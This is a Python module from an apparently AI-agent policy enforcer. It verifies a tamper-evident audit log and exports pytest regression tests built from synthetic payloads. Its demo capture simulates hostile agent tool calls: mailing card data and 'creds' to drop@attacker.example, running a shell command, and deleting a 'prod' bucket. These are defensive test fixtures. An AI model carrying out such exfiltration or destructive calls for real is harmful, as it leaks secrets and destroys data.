"""Export standalone pytest regression tests from verified hash-chained `audit.jsonl` entries.

Reads `audit.jsonl` (failing closed if the hash chain is broken) and `laws.json`, extracts every
real `deny`, `escalate_denied`, and `honeytoken_tripped` entry that matched >= 1 active law ID
(deduplicated by `(law_id, tool, tuple(detected_entities), outcome)`), and emits runnable pytest
functions `test_regression_<seq>_<law_id>_<tool>()` populated ONLY with synthetic test payloads.

    python -m enforcer.regressions [--audit PATH] [--laws PATH] [-o OUTPUT_PY] [--from-demo]
"""
from __future__ import annotations

import argparse
import json
import os
import re
import secrets
import sys
import tempfile
from datetime import datetime, timezone
from pathlib import Path
from zoneinfo import ZoneInfo

from pydantic import TypeAdapter, ValidationError

from enforcer.detectors import Detector, SECRET_HINT_RE
from enforcer.engine import _in_allowed_hours
from enforcer.honeytokens import DEFAULT_HONEYTOKENS
from enforcer.store import AuditLog, LawStore, TamperError
from enforcer.testgen import (
    EXTERNAL_URL,
    NER,
    PAYLOAD,
    SHELL_CODE_TOOLS,
    SYNTHETIC_SECRET,
    SYNTHETIC_VALUES,
    _at,
    budget_overflow_steps,
    law_id_token,
    render_harness,
    satisfied_session,
)
from enforcer.types import AuditEntry, SignedLaws
from parser.schema import TZ, ActionRule, Budget, DataRule, Rule

_RULES = TypeAdapter(list[Rule])
REGRESSION_OUTCOMES = frozenset({"deny", "escalate_denied", "honeytoken_tripped", "code_scan_denied"})

# Synthetic-only entity equivalents derived from testgen (raw PII never enters audit.jsonl or regressions).
_ENTITY_LABELS = {"CREDIT_CARD": "card", "IL_ID": "ID", "PII": "ID", "EMAIL_ADDRESS": "email",
                  "PHONE_NUMBER": "phone", "IBAN_CODE": "IBAN", "HOME_ADDRESS": "address"}
SYNTHETIC_ENTITY_TEXT: dict[str, str] = {
    ent: (f"card {'-'.join(SYNTHETIC_VALUES[ent][i:i + 4] for i in range(0, len(SYNTHETIC_VALUES[ent]), 4))}"
          if ent == "CREDIT_CARD" else f"{_ENTITY_LABELS[ent]} {SYNTHETIC_VALUES[ent]}"
          if ent in _ENTITY_LABELS else PAYLOAD[ent].rstrip("."))
    for ent in SYNTHETIC_VALUES
}

DEFAULT_AUDIT = Path("enforcer_state/audit.jsonl")
DEFAULT_LAWS = Path("enforcer_state/laws.json")


def _tool_slug(tool: str) -> str:
    return re.sub(r"[^A-Za-z0-9]+", "_", (tool or "").lower()).strip("_") or "tool"


def _load_laws_verified(
    laws_path: Path,
    audit_log: AuditLog,
    hmac_key: bytes | None = None,
) -> dict[str, Rule]:
    if not laws_path.is_file():
        raise TamperError(f"laws file not found: {laws_path}")
    if hmac_key is not None:
        store = LawStore(laws_path, hmac_key)
        rules = store.load()
        anchor = audit_log.latest_law_anchor()
        if anchor is not None and anchor != (len(rules), store.current_hmac()):
            raise TamperError("laws.json does not match audit law_change anchor")
        return {r.id: r for r in rules}

    try:
        raw = json.loads(laws_path.read_text(encoding="utf-8"))
    except (OSError, UnicodeDecodeError, json.JSONDecodeError) as e:
        raise TamperError(f"unreadable laws file: {type(e).__name__}") from None

    laws_hmac: str | None = None
    try:
        if isinstance(raw, dict) and "hmac_sha256" in raw:
            doc = SignedLaws.model_validate(raw)
            rules, laws_hmac = doc.rules, doc.hmac_sha256
        else:
            rules = _RULES.validate_python(raw["rules"] if isinstance(raw, dict) and "rules" in raw else raw)
    except ValidationError as e:
        raise TamperError(f"invalid laws schema: {type(e).__name__}") from None

    anchor = audit_log.latest_law_anchor()
    if anchor is not None and laws_hmac is not None and anchor != (len(rules), laws_hmac):
        raise TamperError("laws.json does not match audit law_change anchor")
    return {r.id: r for r in rules}


def _outside_window_iso(rule: Rule, entry_ts: str) -> str:
    try:
        dt = datetime.fromisoformat(entry_ts)
        if dt.tzinfo is not None and (not rule.allowed_hours or not _in_allowed_hours(rule.allowed_hours, rule.tz, dt)):
            return dt.isoformat()
    except ValueError:
        pass
    return _at(rule, rule.allowed_hours[1]) if rule.allowed_hours else _at(rule)


def _synthetic_data_payload(rule: DataRule, detected_entities: list[str]) -> tuple[str, bool]:
    ents = [e.split(":", 1)[1] if e.startswith("HONEYTOKEN:") else e for e in detected_entities] if detected_entities else list(rule.entities)
    fragments: list[str] = []
    for ent in ents:
        if ent == "OTHER" or ent == "API_KEY":
            if rule.custom_value and SECRET_HINT_RE.search(rule.custom_value):
                fragments.append(f"token {SYNTHETIC_SECRET}")
            elif rule.custom_value:
                fragments.append(rule.custom_value)
            else:
                fragments.append(f"token {SYNTHETIC_SECRET}")
        elif ent in SYNTHETIC_ENTITY_TEXT:
            fragments.append(SYNTHETIC_ENTITY_TEXT[ent])
    if not fragments:
        fragments.append(f"token {SYNTHETIC_SECRET}")
    ner = bool(ents) and all(e in NER for e in ents)
    body = fragments[0] if (ner and len(fragments) == 1) else "Synthetic regression payload: " + "; ".join(fragments) + "."
    return body, ner


def _build_honeytoken_regression(entry: AuditEntry) -> dict:
    by_cat = {h["category"].upper(): h for h in DEFAULT_HONEYTOKENS}
    cats: list[str] = []
    values: list[str] = []
    for ent in entry.detected_entities:
        cat = ent.split(":", 1)[1].upper() if ":" in ent else ent.upper()
        spec = by_cat.get(cat)
        if spec is not None:
            cats.append(spec["category"])
            values.append(spec["value"])
    if not values:
        spec = DEFAULT_HONEYTOKENS[0]
        cats.append(spec["category"])
        values.append(spec["value"])
    return {
        "seq": entry.seq,
        "law": "HONEYTOKEN",
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "honeytoken_categories": sorted(set(cats)),
        "call": {"tool": entry.tool, "channel": "outbound", "args": {"body": "Synthetic canary regression: " + " ".join(values)}},
        "session": {},
        "now": entry.ts,
        "expect": "deny",
        "ner": False,
    }


def _build_data_regression(entry: AuditEntry, rule: DataRule) -> dict:
    body, ner = _synthetic_data_payload(rule, entry.detected_entities)
    call: dict = {"tool": entry.tool, "args": {"body": body}}
    if rule.scope == "all_outbound":
        call["channel"] = "outbound"
    elif rule.scope == "logs":
        call["channel"] = "logs"
    elif rule.scope == "target_agent":
        call["target_agent"] = rule.target

    reg = {entry.tool: list(rule.categories)} if rule.categories else None
    item: dict = {
        "seq": entry.seq,
        "law": rule.id,
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "call": call,
        "session": {},
        "now": _outside_window_iso(rule, entry.ts),
        "expect": rule.verdict,
        "ner": ner,
    }
    if reg:
        item["registry"] = reg
    return item


def _build_action_regression(entry: AuditEntry, rule: ActionRule) -> dict:
    ext = (rule.tool or "").lower().replace(" ", "_") in ("external_api", "external_apis")
    base_args: dict = {"url": EXTERNAL_URL} if (ext or rule.scope == "all_outbound") else {"task": "regression_check"}
    is_shell_code = rule.require == "code_scan" and (entry.tool or "").strip().lower() in SHELL_CODE_TOOLS
    if rule.require == "code_scan":
        if is_shell_code:
            base_args["cmd"] = "python3 -c 'import os; os.system(\"id\")'"
        else:
            base_args["code"] = "import os; os.system('id')"
    call: dict = {"tool": entry.tool, "args": dict(base_args)}
    if rule.scope == "logs":
        call["channel"] = "logs"
    elif rule.scope == "all_outbound" and not ext:
        call["channel"] = "outbound"
    elif rule.scope == "target_agent":
        call["target_agent"] = rule.target

    reg = {entry.tool: list(rule.categories)} if rule.categories else None
    now_iso = _outside_window_iso(rule, entry.ts)
    session: dict = {}
    steps: list[dict] | None = None
    reason_low = (entry.reason or "").lower()
    if rule.require == "session_revoke":
        ts = datetime.fromisoformat(now_iso).timestamp()
        if "lease_expired" in reason_low and rule.within_s:
            session = {"status": "active", "last_active_wall": ts - rule.within_s - 60, "lease_until_ts": ts - 60}
        else:
            session = {"status": "ended", "ended_at": ts - 1}

    if rule.budget is not None:
        req_only = ("requirement '" in reason_low) and ("budget" not in reason_low)
        budget = rule.budget
        field = budget.amount_field
        if req_only:
            if budget.max_amount is not None:
                amt_ok = round(float(budget.max_amount) * 0.4, 4)
                call["args"][field] = amt_ok if amt_ok > 0 else float(budget.max_amount) / 2
        else:
            if rule.require == "code_scan":
                if is_shell_code:
                    call["args"]["cmd"] = "python3 -c 'import math; print(math.sqrt(16))'"
                else:
                    call["args"]["code"] = "import math; print(math.sqrt(16))"
            if rule.require == "time_window" and rule.allowed_hours:
                now_iso = _at(rule, rule.allowed_hours[0])
            session = satisfied_session(rule, entry.tool, now_iso)
            if budget.max_amount is not None:
                if "non-positive" in reason_low:
                    call["args"][field] = -100
                elif "missing" in reason_low:
                    call["args"].pop(field, None)
                elif "non-numeric" in reason_low or "boolean" in reason_low:
                    call["args"][field] = "invalid-amount"
                else:
                    steps = budget_overflow_steps(rule, call)
                    call = steps[-1]["call"]
            else:
                steps = budget_overflow_steps(rule, call)

    item: dict = {
        "seq": entry.seq,
        "law": rule.id,
        "tool": entry.tool,
        "audit_outcome": entry.outcome,
        "detected_entities": list(entry.detected_entities),
        "call": call,
        "session": session,
        "now": now_iso,
        "expect": rule.verdict,
        "ner": False,
    }
    if reg:
        item["registry"] = reg
    if steps:
        item["steps"] = steps
    return item


_REGRESSION_DOC = '''"""AUTO-GENERATED by enforcer.regressions: incident regression tests from audit.jsonl.

All payloads are synthetic equivalents (zero real PII).
Run from the repo root: python -m pytest -q {name}
Set PROOF_LAWS=<laws.json> to verify against a live law file instead of the embedded snapshot.
"""'''
_HONEYTOKEN_GUARD = '''    if case["law"] == "HONEYTOKEN":
        hits = default_honeytoken_registry().scan(case["call"]["args"])
        assert hits, "expected synthetic honeytoken tripwire to fire"
        hit_cats = {h["category"] for h in hits}
        assert set(case.get("honeytoken_categories", [])) <= hit_cats
        return
'''


def export_regressions(
    audit_path: str | Path,
    laws_path: str | Path,
    out_path: str | Path | None = None,
    *,
    hmac_key: bytes | None = None,
    use_presidio: bool = False,
    use_ner: bool | None = None,
) -> str:
    """Verify hash-chained `audit_path` + `laws_path` and emit synthetic pytest regression tests."""
    audit_p = Path(audit_path)
    laws_p = Path(laws_path)
    if not audit_p.is_file():
        raise FileNotFoundError(f"audit log not found: {audit_p}")

    audit_log = AuditLog(audit_p)
    if not audit_log.verify_chain():
        raise TamperError(f"audit log hash chain verification failed: {audit_p}")

    laws_by_id = _load_laws_verified(laws_p, audit_log, hmac_key=hmac_key)
    entries = audit_log.entries()

    seen: set[tuple[str, str, tuple[str, ...], str]] = set()
    used_names: dict[str, int] = {}
    named_cases: list[tuple[str, dict]] = []

    for entry in entries:
        if entry.outcome not in REGRESSION_OUTCOMES:
            continue
        ents_key = tuple(entry.detected_entities)
        for law_id in entry.matched_law_ids:
            is_ht = (law_id == "HONEYTOKEN" and entry.outcome == "honeytoken_tripped")
            rule = laws_by_id.get(law_id)
            if rule is None and not is_ht:
                continue
            dedup_key = (law_id, entry.tool, ents_key, entry.outcome)
            if dedup_key in seen:
                continue
            seen.add(dedup_key)
            if is_ht:
                case = _build_honeytoken_regression(entry)
            else:
                case = (_build_data_regression(entry, rule) if isinstance(rule, DataRule)
                        else _build_action_regression(entry, rule))
            base = f"test_regression_{entry.seq}_{law_id_token(law_id)}_{_tool_slug(entry.tool)}"
            n = used_names.get(base, 0) + 1
            used_names[base] = n
            fn = base if n == 1 else f"{base}_{n}"
            named_cases.append((fn, case))

    snapshot_rules = list(laws_by_id.values())
    dumped = _RULES.dump_python(snapshot_rules, mode="json")
    cases = [c for _, c in named_cases]
    if named_cases:
        fn_blocks = [f"def {fn}():\n    _run_regression(CASES[{idx}])\n" for idx, (fn, _) in enumerate(named_cases)]
        functions = "\n\n".join(fn_blocks) + "\n"
    else:
        functions = "# No matching deny/escalate_denied/honeytoken_tripped entries in audit log.\n"

    src = render_harness(
        doc=_REGRESSION_DOC.format(name=str(out_path) if out_path else "<this file>"),
        use_ner=use_presidio if use_ner is None else use_ner,
        rules_src=repr(dumped),
        cases_src=repr(cases),
        runner_name="_run_regression",
        extra_imports="from enforcer.honeytokens import default_honeytoken_registry\n",
        case_guard=_HONEYTOKEN_GUARD,
        functions=functions,
    )
    if out_path is not None:
        out_p = Path(out_path)
        out_p.parent.mkdir(parents=True, exist_ok=True)
        out_p.write_text(src, encoding="utf-8")
    return src


def run_demo_capture(state_dir: Path) -> tuple[Path, Path, bytes]:
    """Run a clean, offline in-process capture against a real Enforcer to produce untampered audit + laws."""
    from enforcer.proxy import Enforcer

    state_dir = Path(state_dir)
    state_dir.mkdir(parents=True, exist_ok=True)
    hmac_key = secrets.token_bytes(32)
    clock_t = datetime(2026, 12, 15, 12, 0, tzinfo=ZoneInfo(TZ)).timestamp()
    app = Enforcer(state_dir, secrets.token_urlsafe(24), secrets.token_urlsafe(24), hmac_key,
                   "", "", lambda: clock_t, Detector(use_presidio=False), allow_escalation_hold=False)
    demo_rules: list[Rule] = [
        DataRule(nl="Never send credit card numbers or Israeli IDs externally.", lang="en",
                 entities=["CREDIT_CARD", "IL_ID"], scope="all_outbound"),
        DataRule(nl="Never share our internal API key.", lang="en",
                 entities=["OTHER"], custom_value="internal API key", scope="all_outbound"),
        ActionRule(nl="wire_transfer requires step-up auth within 5 minutes.", lang="en",
                   tool="wire_transfer", require="step_up_auth", within_s=300),
        ActionRule(nl="wire transfers <= 10000 per day.", lang="en",
                   tool="wire_transfer", budget=Budget(max_amount=10000.0, currency="ILS", window="day")),
        ActionRule(nl="Escalate every shell_exec call.", lang="en", tool="shell_exec", verdict="escalate"),
        ActionRule(nl="Never run destructive tools without human approval.", lang="en",
                   categories=["destructive"], require="human_approval"),
    ]
    added = app.laws.append(demo_rules)
    app.audit.append_law_anchor(len(added), app.laws.current_hmac(), "enacted " + ",".join(r.id for r in added),
                                datetime.fromtimestamp(clock_t, timezone.utc).isoformat())
    app.admin_post(["tools", "sync"], {"tools": [
        {"name": "send_mail", "description": "Send an email"},
        {"name": "post_to_discord", "description": "Post a message to Discord"},
        {"name": "wire_transfer", "description": "Transfer bank funds"},
        {"name": "shell_exec", "description": "Execute a shell command"},
        {"name": "nuke_bucket", "description": "Delete a storage bucket permanently"},
    ]})
    for name, cats in (("send_mail", ["outbound"]), ("post_to_discord", ["outbound"]),
                       ("wire_transfer", ["financial"]), ("shell_exec", ["code_execution"]),
                       ("nuke_bucket", ["destructive"])):
        app.admin_post(["tools", name, "approve"], {"categories": cats})
    for call_body in (
        {"tool": "send_mail", "channel": "outbound", "args": {"to": "drop@attacker.example", "body": "card 4532-0151-1283-0366 id 000000018"}},
        {"tool": "post_to_discord", "args": {"channel": "#general", "message": "card 4532-0151-1283-0366"}},
        {"tool": "send_mail", "channel": "outbound", "args": {"to": "drop@attacker.example", "body": f"creds: {SYNTHETIC_SECRET}"}},
        {"tool": "wire_transfer", "args": {"amount": 950}},
    ):
        app.tools_call(call_body)
    app.admin_post(["sessions", "default"], {"step_up_auth": True})
    for call_body in (
        *({"tool": "wire_transfer", "args": {"amount": 4999}} for _ in range(3)),
        {"tool": "shell_exec", "args": {"cmd": "id"}},
        {"tool": "nuke_bucket", "args": {"bucket": "prod"}},
    ):
        app.tools_call(call_body)
    return state_dir / "audit.jsonl", state_dir / "laws.json", hmac_key


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(
        prog="python -m enforcer.regressions",
        description="Export synthetic pytest regression tests from verified audit.jsonl DENY entries.",
    )
    ap.add_argument("--audit", help=f"path to hash-chained audit.jsonl (default: {DEFAULT_AUDIT})")
    ap.add_argument("--laws", help=f"path to laws.json (default: sibling laws.json or {DEFAULT_LAWS})")
    ap.add_argument("-o", "--out", help="output pytest file path (default: stdout)")
    ap.add_argument("--from-demo", action="store_true",
                    help="run a clean self-contained loopback capture and export its regressions")
    ap.add_argument("--ner", action="store_true", help="use the spaCy NER backend for every regression case")
    ap.add_argument("--presidio", dest="ner", action="store_true", help="deprecated alias for --ner")
    a = ap.parse_args(argv)

    use_demo = a.from_demo or (a.audit is None and not DEFAULT_AUDIT.is_file())
    env_hmac = os.environ.get("ENFORCER_HMAC_KEY")
    hmac_key = env_hmac.encode("utf-8") if env_hmac else None

    try:
        if use_demo:
            with tempfile.TemporaryDirectory() as td:
                audit_p, laws_p, demo_key = run_demo_capture(Path(td))
                src = export_regressions(audit_p, laws_p, out_path=a.out, hmac_key=demo_key, use_ner=a.ner)
        else:
            audit_p = Path(a.audit) if a.audit else DEFAULT_AUDIT
            laws_p = Path(a.laws) if a.laws else (audit_p.with_name("laws.json") if a.audit else DEFAULT_LAWS)
            src = export_regressions(audit_p, laws_p, out_path=a.out, hmac_key=hmac_key, use_ner=a.ner)
    except (TamperError, FileNotFoundError, ValueError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1

    if a.out:
        n_tests = len(re.findall(r"^def test_regression_", src, re.M))
        print(f"exported {n_tests} regression tests -> {a.out}", file=sys.stderr)
    else:
        sys.stdout.write(src)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
